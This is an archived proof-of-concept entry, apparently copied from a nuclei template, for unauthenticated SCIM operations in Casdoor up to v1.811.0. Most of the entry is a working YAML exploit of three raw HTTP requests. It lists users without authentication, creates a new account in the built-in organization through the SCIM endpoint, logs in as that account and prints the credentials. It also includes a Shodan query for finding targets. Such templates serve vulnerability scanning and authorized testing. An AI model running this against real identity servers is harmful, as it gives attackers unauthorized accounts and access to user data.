---
title: 'casdoor-unauth-operations: Casdoor <=v1.811.0 - Unauthenticated SCIM Operations'
cve: ''
severity: 高危
type: ''
vendor: ''
product: casdoor
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/casdoor-unauth-operations.yaml
biupoc_url: https://poc.biu.life/ti/qwxhjKUSsoksYjlmYQ0ZBzRcDt0Ie9Mw0ySPSv3Ogejn7ipE_uqaA_3L9Pd0IG0IQpf5c_8TTtYYUqNUkYTJApEineVbK8qohUJOw78r2ZBmzKrnhwt17Ug
references:
- https://github.com/advisories/GHSA-8w8f-h4cm-c4pg
- https://blog.moeworld.tech/2025/05/09/cve-2025-4210-casdoor-v1-811-0-unauthenticated-scim-operations/
- https://pentest-tools.com/vulnerabilities-exploits/casdoor-v18110-unauthenticated-scim-operations_26299
- https://www.doyensec.com/resources/Doyensec_Advisory_UnauthenticatedSCIM-CasdoorIdP.pdf
- https://blog.doyensec.com/2025/05/08/scim-hunting.html
- https://github.com/casdoor/casdoor
- https://casdoor.github.io/docs/scim/overview/
---

# casdoor-unauth-operations: Casdoor <=v1.811.0 - Unauthenticated SCIM Operations

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qwxhjKUSsoksYjlmYQ0ZBzRcDt0Ie9Mw0ySPSv3Ogejn7ipE_uqaA_3L9Pd0IG0IQpf5c_8TTtYYUqNUkYTJApEineVbK8qohUJOw78r2ZBmzKrnhwt17Ug) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：casdoor
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Detects unauthorized SCIM (System for Cross-domain Identity Management) operations in Casdoor versions ≤1.811.0, allowing unauthenticated access to user management functionalities.

## PoC

```yaml
id: casdoor-unauth-operations

info:
  name: Casdoor <=v1.811.0 - Unauthenticated SCIM Operations
  author: iamnoooob,rootxharsh,pdresearch
  severity: critical
  description: |
    Detects unauthorized SCIM (System for Cross-domain Identity Management) operations in Casdoor versions ≤1.811.0, allowing unauthenticated access to user management functionalities.
  metadata:
    verified: true
    max-request: 3
    shodan-query: html:"Casdoor"
  tags: casdoor,unauth,intrusive,misconfig,vuln

variables:
  username: "{{randstr}}"
  password: "{{randstr_1}}"
  email: "{{username}}@oast.fun"

http:
  - raw:
      - |
        GET /scim/Users HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body,"urn:ietf:params:scim:schemas:core:2.0:User","Resources", "emails")'
          - 'contains(header,"casdoor_session_id") && status_code == 200'
        condition: and
        internal: true

  - raw:
      - |
        POST /scim/Users HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/scim+json-H

        {"active":true,"displayName":"Admin","emails":[{"value":"{{email}}"}],"password":"{{password}}","nickName":"{{username}}","schemas":["urn:ietf:params:scim:schemas:core:2.0:User","urn:ietf:params:scim:schemas:extension:enterprise:2.0:User"],"urn:ietf:params:scim:schemas:extension:enterprise:2.0:User":{"organization":"built-in"},"userName":"{{username}}","userType":"normal-user"}

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body,"urn:ietf:params:scim:schemas:core:2.0:User",username)'
          - 'status_code == 201'
        internal: true
        condition: and

  - raw:
      - |
        POST /api/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: text/plain;charset=UTF-8

        {"application":"app-built-in","organization":"built-in","username":"{{username}}","autoSignin":true,"password":"{{password}}","signinMethod":"Password","type":"login"}

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body,"\"status\": \"ok\"","data","msg","sub")'
          - 'status_code == 200'
        condition: and

    extractors:
      - type: dsl
        dsl:
          - '"Username: " + username'
          - '"Password: " + password'
# digest: 490a00463044022012e2c2f0eb3823a7d4efc21b7d629278c685e3f898212acedbc9f694111cd75302207eeff4ccc4c866dbd2c3940b51eaf01b5810d485aa21753c009944e19fe04c85:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_casdoor-unauth-operations-casdoor-v1-811-0-unauthenticated-scim-operations.yaml`](../../pocs/2025/2025_casdoor-unauth-operations-casdoor-v1-811-0-unauthenticated-scim-operations.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/casdoor-unauth-operations.yaml
- https://github.com/advisories/GHSA-8w8f-h4cm-c4pg
- https://blog.moeworld.tech/2025/05/09/cve-2025-4210-casdoor-v1-811-0-unauthenticated-scim-operations/
- https://pentest-tools.com/vulnerabilities-exploits/casdoor-v18110-unauthenticated-scim-operations_26299
- https://www.doyensec.com/resources/Doyensec_Advisory_UnauthenticatedSCIM-CasdoorIdP.pdf
- https://blog.doyensec.com/2025/05/08/scim-hunting.html
- https://github.com/casdoor/casdoor
- https://casdoor.github.io/docs/scim/overview/
